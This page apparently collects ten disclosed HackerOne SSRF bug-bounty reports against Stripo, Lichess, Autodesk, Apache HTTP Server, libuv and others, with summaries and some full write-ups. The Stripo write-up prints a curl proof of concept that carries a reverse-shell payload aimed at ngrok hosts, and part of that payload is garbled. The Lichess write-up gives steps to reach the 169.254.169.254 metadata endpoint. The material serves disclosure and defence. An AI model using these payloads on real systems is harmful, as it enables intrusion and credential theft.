---
title: "Server-Side Request Forgery (SSRF)"
description: "10 disclosed Server-Side Request Forgery (SSRF) reports."
sidebar:
  order: 3
  badge:
    text: "10"
---

**10** disclosed reports classified as **Server-Side Request Forgery (SSRF)**.

Severity breakdown: <span class="sev sev-critical">critical</span> 5 · <span class="sev sev-high">high</span> 5

### [[my.stripo.email] Blind SSRF Vulnerability in Stripo App Export via Missing Endpoints Export Email Message to Zapier](https://hackerone.com/reports/2932960)

<span class="sev sev-critical">critical</span> **Stripo Inc** by odaysec · HackerOne · disclosed 2025-12-01

A critical Blind SSRF (Server-Side Request Forgery) vulnerability was identified in the export service of the Stripo app. The vulnerability existed in the endpoint `/exportservice/v3/exports/WEBHOOK/accounts`, where malicious input could be provided in the `webhookUrl` parameter, triggering SSRF and allowing the server to make unauthorized HTTP requests to attacker-controlled systems.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
## Introduction Vulnerability Overview
This presentation covers a critical Blind SSRF (Server-Side Request Forgery) vulnerability identified in Stripo's export service. SSRF vulnerabilities allow attackers to manipulate a server to make arbitrary requests to internal or external systems, potentially leading to severe security breaches. The vulnerability exists in the endpoint `/exportservice/v3/exports/WEBHOOK/accounts`. By providing malicious input in the `webhookUrl` parameter, an attacker can trigger SSRF, allowing the server to make unauthorized HTTP requests to attacker-controlled systems.

## Exploitation Details

### Proof of Concept (PoC)
The following `curl` command demonstrates the vulnerability exploitation:
https://my.stripo.email/editor/v5/1529528/email/8891640
ʼʼʼbash
curl -i -X POST 'https://my.stripo.email/bapi/exportservice/v3/exports/WEBHOOK/accounts/52027412' \
--data '{
  "id": 52027412,
  "name": "sh -i & devtcp192.168.100.3 0&1",
  "oAuthRequired": false,
  "authLink": null,
  "draft": false,
  "destination": "WEBHOOK",
  "properties": {
    "headers": [
      {
        "name": "sh -i >& /dev/tcp/192.168.100.3/9001 0>&1",
        "value": "sh -i >& /dev/tcp/192.168.100.3/9001 0>&1"
      }
    ],
    "accountName": "sh -i & devtcpbe7e-101-255-157-9.ngrok-free.app9001 0&1",
    "webhookUrl": "https://cd7c-101-255-157-9.ngrok-free.app/sh -i & devtcpbe7e-101-255-157-9.ngrok-free.app9001 0&1",
    "webhookType": "CUSTOM"
  },
  "public": false
}'
ʼʼʼ
Resulting HTTP Request
When processed, the application generates the following HTTP request to the specified `webhookUrl`:
ʼʼʼ
POST /webhook/sh%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.100.3%2F9001%200%3E%261/ HTTP/1.1
Host: 5290-101-255-157-9.ngrok-free.app
User-Agent: Apache-HttpClient/4.5.14 (Java/21.0.5)
Content-Length: 104
Accept: application/json
Accept-Encoding: gzip,deflate
Traceparent: 00-58ae5f178436f516dfed5bcabe66e0a4-6f1c4d73cae918b9-00
X-Forwarded-For: 54.247.167.106
X-Forwarded-Host: 5290-101-255-157-9.ngrok-free.app
X-Forwarded-Proto: https
ʼʼʼ
HTTP Request via Burp Suite
ʼʼʼ
POST /bapi/exportservice/v3/exports/WEBHOOK/accounts/52027412 HTTP/1.1
Host: my.stripo.email
Content-Type: application/json
Content-Length: 457

{
  "id": 52027412,
  "name": "sh -i & devtcp192.168.100.3 0&1",
  "oAuthRequired": false,
  "authLink": null,
  "draft": false,
  "destination": "WEBHOOK",
  "properties": {
    "headers": [
      {
        "name": "sh -i >& /dev/tcp/192.168.100.3/9001 0>&1",
        "value": "sh -i >& /dev/tcp/192.168.100.3/9001 0>&1"
      }
    ],
    "accountName": "sh -i & devtcpbe7e-101-255-157-9.ngrok-free.app9001 0&1",
    "webhookUrl": "https://cd7c-101-255-157-9.ngrok-free.app/sh -i & devtcpbe7e-101-255-157-9.ngrok-free.app9001 0&1",
    "webhookType": "CUSTOM"
  },
  "public": false
}
ʼʼʼ
**Payload:**
ʼʼʼjs
{
  "id": 52027412,
  "name": "sh -i & devtcp192.168.100.3 0&1",
  "oAuthRequired": false,
  "authLink": null,
  "draft": false,
  "destination": "WEBHOOK",
  "properties": {
    "headers": [
      {
        "name": "sh -i >& /dev/tcp/192.168.100.3/9001 0>&1",
        "value": "sh -i >& /dev/tcp/192.168.100.3/9001 0>&1"
      }
    ],
    "accountName": "sh -i & devtcpbe7e-101-255-157-9.ngrok-free.app9001 0&1",
    "webhookUrl": "https://cd7c-101-255-157-9.ngrok-free.app/sh -i & devtcpbe7e-101-255-157-9.ngrok-free.app9001 0&1",
    "webhookType": "CUSTOM"
  },
  "public": false
}
ʼʼʼ
{F3939737}

## Impact

**Data Exfiltration**:
  - Attackers can leverage SSRF to access sensitive internal network data, such as cloud metadata, internal API endpoints, or other restricted services.  `port-scan`
  - Missing Endpoints Export Email Message to Zapier
  - Control character allowed in Export Email Message to Zapier
  - URL Not have filthered as `webhook/email.tar.gz`
  - Internal Resource Access: Blind SSRF allows accessing internal services or endpoints, bypassing network restrictions.
  - Chained Attacks: It could lead to advanced exploitation, such as retrieving sensitive metadata or executing remote commands.
```

</details>

---

### [Server-Side Request Forgery (SSRF) via Game Export API](https://hackerone.com/reports/3165242)

<span class="sev sev-critical">critical</span> **Lichess** by oblivionsage · HackerOne · disclosed 2025-06-03

The Lichess game export API was found to be vulnerable to Server-Side Request Forgery (SSRF) due to insufficient input validation of the "players" parameter. This allowed an attacker to make the Lichess server send arbitrary HTTP requests to external URLs, potentially exposing sensitive information.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
# Summary

Hello Lichess Team,

I found a Server-Side Request Forgery vulnerability in the game export functionality. An attacker can make the Lichess server send HTTP requests to arbitrary URLs by manipulating the `players` parameter. This works on public endpoints that don't require any authentication





# Description:

The issue is in the game export API endpoints that accept a `players` parameter. When I looked at the code, I noticed that this parameter gets passed directly to `RealPlayerApi.apply()` without any URL validation


Here's the problematic flow I found:



In `app/controllers/Game.scala`:

ʼʼʼbash
val config = GameApiV2.OneConfig(
  format = GameApiV2.Format.byRequest,
  imported = getBool("imported"),
  flags = requestPgnFlags(extended = true),
  playerFile = get("players")  // User input taken directly
)
ʼʼʼ


Then in `modules/api/src/main/GameApiV2.scala`:


ʼʼʼbash
realPlayers                  <- config.playerFile.so(realPlayerApi.apply)
ʼʼʼ

And finally in `modules/web/src/main/RealPlayer.scala`

ʼʼʼbash
def apply(url: String): Fu[Option[RealPlayers]] = cache.get(url)
// This leads to:
ws.url(url).withRequestTimeout(3.seconds).get()
ʼʼʼ


The `get("players")` method directly reads from HTTP query parameters without any validation. The `so()` method executes the function when the Option contains a value, so any URL I provide gets passed straight to the HTTP client




# PoC

Note: I discovered this vulnerability through source code analysis and then confirmed it by testing live on the official Lichess website. The following PoC demonstrates the issue as it exists in the production environment

1. Pick any valid game ID from Lichess (like from a recent game)

{F4390928}

2. Make a request to: `/game/export/[GAME_ID]?players=http://169.254.169.254/latest/meta-data/ `

3. The server will make an HTTP request to the provided URL

4. You can also test with: `/api/games/export/_ids?players=[URL]` or `/api/games/user/[USERNAME]?players=[URL] `

5. Monitor your server logs or use a service like webhook.site to confirm the request


{F4390944}

{F4390945}

# Mitigation:

To fix this, you should:

+ Add URL validation to only allow specific trusted domains for the `players` parameter

+ Implement a whitelist of allowed URLs or URL patterns

+ Consider removing the feature entirely if it's not critical

+ Add authentication requirements for these endpoints

+ Block requests to private IP ranges (127.x.x.x, 192.168.x.x, 10.x.x.x, 169.254.x.x) (For security and ethical reasons, I did not send any actual requests to these IP addresses. If required, I can provide my own IP address or any additional information for verification purposes)


The fix should be in `RealPlayerApi.apply()` method to validate the URL before making any HTTP requests.


https://cwe.mitre.org/data/definitions/918.html

## Impact

An attacker could use this to:

+ Access cloud metadata services (AWS, GCP) to steal credentials and configuration
+ Scan internal networks and discover internal services
+ Access internal APIs and admin panels that aren't exposed to the internet
+ Potentially read sensitive internal data or configuration files
+ Perform port scanning of internal infrastructure

This is particularly concerning because the endpoints are public - no authentication needed. Also, since it's on a high-traffic site like Lichess, an attacker could potentially use this to bypass IP-based restrictions on internal services
```

</details>

---

### [SSRF in Autodesk Rendering leading to account takeover](https://hackerone.com/reports/3024673)

<span class="sev sev-critical">critical</span> **Autodesk** by metereorpreter · HackerOne · disclosed 2025-03-18

A server side request forgery (SSRF) vulnerability was discovered in Autodesk Rendering. The vulnerability could have allowed an attacker to gain control of a victim's account while they were logged in. Autodesk has fixed the vulnerability.

---

### [[SSRF] my.stripo.email via the setup-wizard parameter](https://hackerone.com/reports/1622432)

<span class="sev sev-critical">critical</span> **Stripo Inc** by deb0con · HackerOne · disclosed 2024-02-15

A vulnerability in the setup wizard allowed SSRF. The issue has been resolved.

---

### [Server Side Request Forgery (SSRF) via Analytics Reports](https://hackerone.com/reports/2262382)

<span class="sev sev-critical">critical</span> **HackerOne** by hacker1_staff · HackerOne · disclosed 2023-12-08

We recently received a critical server-side request forgery (SSRF) vulnerability report through our bug bounty program. The issue allowed attackers to make internal requests from our application servers by exploiting a lack of output sanitization in an error message. By crafting malicious requests, an attacker could have accessed internal AWS services and obtained temporary credentials.

Upon receiving the report, we were able to reproduce and verify the issue. We have implemented a fix that is now deployed in production. We have also added regression tests to prevent future occurrences of this vulnerability.  

Our forensic investigation concluded that there is no evidence this issue was exploited prior to the report.

We have rated this vulnerability CVSSv3 10 (Critical) based on the potential impact of exposed credentials.

Based on the severity, business impact, and quality of this report, we have awarded a bounty of $25,000.  

We want to thank @mega7 for sending in their report; reports like

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
Hello Gents, I would like to report an issue where attackers are able to read internal files via an SSRF vulnerability.


## Proof of concept

+ ███

## Impact

SSRF.

Thanks and have a nice day!
```

</details>

---

### [External service interaction (HTTP)](https://hackerone.com/reports/2731133)

<span class="sev sev-high">high</span> **AWS VDP** by hesham_elsheme · HackerOne · disclosed 2024-10-04

The External Service Interaction vulnerability was discovered in a URL. The vulnerability allowed an attacker to induce the application to interact with arbitrary external services such as DNS and HTTP. This vulnerability was outside the scope of the program, as the related infrastructure had been previously deprecated.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
There is External service interaction ( DNS and HTTP ) vulnerability in
url :  ████ in this video 
F3616801

## Impact

The External Service Interaction arise when it is possible for a attacker to induce application to interact with the arbitrary external service such as DNS HTTP etc.
The External Service Interaction can is not limited to HTTP,HTTPS or DNS, you can lead to FTP, SMTP etc. Such weakness can lead to DDoS attack.
The External Service Interaction can lead to OS Command Injection, DOS Attack, DDOS Attack or Code Manipulation
```

</details>

---

### [SSRF and secret key disclosure found on Turbonomic endpoint](https://hackerone.com/reports/2697592)

<span class="sev sev-high">high</span> **IBM** by mersa-v6 · HackerOne · disclosed 2024-09-19

The SSRF and secret key disclosure vulnerabilities found on the Turbonomic endpoint were reported to IBM, analyzed, and remediated.

---

### [SSRF and secret key disclosure found on Turbonomic endpoint](https://hackerone.com/reports/2697601)

<span class="sev sev-high">high</span> **IBM** by mersa-v6 · HackerOne · disclosed 2024-09-19

The vulnerability of SSRF and secret key disclosure was found on a Turbonomic endpoint and reported to IBM. The issue was analyzed and remediated.

---

### [important: Apache HTTP Server on WIndows UNC SSRF (CVE-2024-38472)](https://hackerone.com/reports/2585385)

<span class="sev sev-high">high</span> **Internet Bug Bounty** by orange · $4,920 · HackerOne · disclosed 2024-07-13 · CVE-2024-38472

The Apache HTTP Server on Windows contained a SSRF vulnerability (CVE-2024-38472) that allowed potential leakage of NTLM hashes to a malicious server. The vulnerability was reported through the official Apache HTTP Server security email on April 1, 2024 and was fixed in version 2.4.60 released on July 1, 2024. Users were recommended to upgrade to the fixed version.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
I reported this vulnerability through the official Apache HTTP Server security email on April 1, 2024, and received a fix along with a CVE number on July 1, 2024. You can check detailed information from there:
> https://httpd.apache.org/security/vulnerabilities_24.html

## Impact

SSRF in Apache HTTP Server on Windows allows to potentially leak NTML hashes to a malicious server via SSRF and malicious requests or content

Users are recommended to upgrade to version 2.4.60 which fixes this issue. Note: Existing configurations that access UNC paths will have to configure new directive "UNCList" to allow access during request processing.
```

</details>

---

### [Libuv: Improper Domain Lookup that potentially leads to SSRF attacks](https://hackerone.com/reports/2429894)

<span class="sev sev-high">high</span> **Internet Bug Bounty** by hunt1 · $4,860 · HackerOne · disclosed 2024-03-29 · CVE-2024-24806

The vulnerability in the libuv library was caused by the improper truncation of hostnames to 256 characters before calling the getaddrinfo function. This behavior allowed the creation of addresses like 0x00007f000001, which were considered valid by getaddrinfo, potentially leading to SSRF attacks and internal API access.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
I recently encountered a challenge in a CTF competition that led me to discover a vulnerability within Node.js, present in all versions after v10. Upon further investigation and code debugging, it became apparent that the vulnerability originated from its direct dependency, `libuv`.

I submitted a report to the Node.js team via HackerOne, and they subsequently connected me with the libuv team. This collaboration resulted in the identification and resolution of the vulnerability, now recorded as CVE-2024-24806.

## Impact

This vulnerability could allow an attacker to craft payloads that results in **SSRF** attacks and **Internal API Access**. Full explanation of vulnerability, PoC and sample scenarios are provided within the original report:
https://github.com/libuv/libuv/security/advisories/GHSA-f74f-cvh7-c6q6
```

</details>

---
